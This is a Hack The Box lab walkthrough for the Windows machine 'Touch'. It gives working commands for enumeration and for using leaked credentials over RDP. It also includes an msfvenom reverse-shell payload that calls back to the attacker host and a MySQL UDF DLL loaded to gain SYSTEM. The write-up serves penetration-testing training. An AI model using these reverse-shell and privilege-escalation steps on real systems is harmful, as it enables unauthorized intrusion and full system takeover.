# Touch\_HTB\_Walkthrough

## Overview

Touch is a Windows machine running a kiosk web application on port `8443`. The web app exposed a device serial and dashboard credentials. Those credentials led to RDP access. A maintenance batch file then revealed the MySQL root password, and a MySQL UDF DLL gave command execution as `NT AUTHORITY\SYSTEM`.

## 1. Port scan

```bash
nmap -sS -Pn -n -p- --min-rate 10000 <TARGET_IP> -oN results.nmap
```

The scan found these open ports:

* `135/tcp` — MSRPC
* `3389/tcp` — RDP
* `5985/tcp` — WinRM
* `8443/tcp` — web application

**Why:** Port `8443` was the web application to inspect. RDP could be useful after finding Windows credentials.

![Nmap scan showing the open ports](../../.gitbook/assets/images2026-12-05_144859.webp)

## 2. Find the web application paths and device serial

Open the login page:

```
http://<TARGET_IP>:8443/login
```

![Nexion DocReader login page](../../.gitbook/assets/images2026-12-05_144919.webp)

The page source gave a hint: the default password was the device serial number. I used `ffuf` to find the API endpoint:

```bash
ffuf -u http://<TARGET_IP>:8443/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories-lowercase.txt \
  -ic -c -t 200 -fs 0

ffuf -u http://<TARGET_IP>:8443/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -ic -c -fs 0
```

The first scan found `/login` and `/api`; the API scan found `/api/status`. The page source hint and API response are shown below.

![Login page source with the default-password hint](../../.gitbook/assets/images2026-12-05_150123.png)

![Directory scan finding login and api](../../.gitbook/assets/images2026-12-05_150703.webp)

![API endpoint scan finding api/status](../../.gitbook/assets/images2026-12-05_151253.webp)

The API response showed this device serial:

```
NX-DH-2024-B7042
```

![API status response with the device serial](../../.gitbook/assets/images2026-12-05_151307.webp)

Using the serial as the device password opened the DeviceHub dashboard.

**Why:** The source code told us the password format, and the API returned the serial needed to log in.

## 3. Get the kiosk credentials and connect over RDP

The dashboard showed scanner and printer information, including credentials behind the `show` links. The scanner credentials provided the kiosk login:

```
Username: kioskuser
Password: K!0sk2026#
```

![DeviceHub dashboard with device details and hidden credentials](../../.gitbook/assets/images2026-12-05_151516.webp)

Connect to the machine over RDP:

```bash
xfreerdp /v:<TARGET_IP> /u:kioskuser /p:'K!0sk2026#'
```

![RDP session opened to the HTB Airways kiosk](../../.gitbook/assets/images2026-12-05_151835.webp)

**Why:** The dashboard exposed credentials that worked for the Windows kiosk account.

## 4. Get a shell and read the user flag

The RDP session opened the HTB Airways self check-in kiosk. Its staff/scanner flow led to a scanner error and a support page that could not be reached.

![Staff authentication screen](../../.gitbook/assets/images2026-12-05_160921.webp)

![Scanner page showing the device offline](../../.gitbook/assets/images2026-12-05_160932.webp)

![Scanner error message](../../.gitbook/assets/images2026-12-05_160942.webp)

![Support page could not be reached](../../.gitbook/assets/images2026-12-05_160951.webp)

I generated a Windows reverse-shell executable, served it from Kali, and caught the connection with a Metasploit `multi/handler` listening on port `4444`:

```bash
msfvenom -p windows/x64/shell/reverse_tcp \
  LHOST=<KALI_IP> LPORT=4444 -f exe -o script.exe

python3 -m http.server 80
```

![Payload generation, HTTP download, and reverse-shell session](../../.gitbook/assets/images2026-12-05_161657.webp)

The shell ran as `KioskUser`. The user flag was on the Desktop:

```
C:\Users\KioskUser\Desktop\user.txt
```

Flag shown in the screenshot:

<figure><img src="../../.gitbook/assets/image (2013).png" alt=""><figcaption></figcaption></figure>

**Why:** The reverse shell gave command-line access as `KioskUser`, so the user flag file could be read.

## 5. Find the MySQL password

Inspect the maintenance files in:

```
C:\ProgramData\HTB Airways
```

The `refresh-dates.bat` script ran MySQL as `root` and contained this password:

```
HTB@irw4ys_DB!2026
```

![Maintenance files in the HTB Airways folder](../../.gitbook/assets/images2026-12-05_174902.webp)

![refresh-dates.bat showing the MySQL root password](../../.gitbook/assets/images2026-12-05_174931.png)

**Why:** The batch file stored the database password directly in its command line.

## 6. Use the MySQL UDF to get SYSTEM

The MySQL plugin folder was writable. Copy the prepared UDF library there and connect to MySQL with the password from the batch file:

```cmd
cd C:\MySQL\lib\plugin
copy C:\Users\KioskUser\Downloads\evil.dll .
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026
```

Register the DLL function in MySQL:

```sql
CREATE FUNCTION sys_exec RETURNS INT SONAME 'evil.dll';
```

![UDF DLL copied to the MySQL plugin folder and function registered](../../.gitbook/assets/images2026-12-05_175021.webp)

Use `sys_exec` to run the reverse-shell payload while the listener is active. The new shell returned as:

```
nt authority\system
```

![SYSTEM shell after the MySQL UDF was used](../../.gitbook/assets/images2026-12-05_175038.webp)

**Why:** MySQL loaded the DLL as a user-defined function. It ran commands with the privileges of the MySQL service, which was `SYSTEM`.

## 7. Finish

From the `SYSTEM` shell, read the Administrator's `root.txt` to complete the machine. The screenshots confirm SYSTEM access but do not show the root flag value.

## Attack path summary

```
8443 web app
  → API serial number and default-password hint
  → DeviceHub dashboard credentials
  → RDP as kioskuser
  → KioskUser shell and user.txt
  → MySQL password in refresh-dates.bat
  → MySQL UDF DLL
  → NT AUTHORITY\SYSTEM
  → root.txt
```
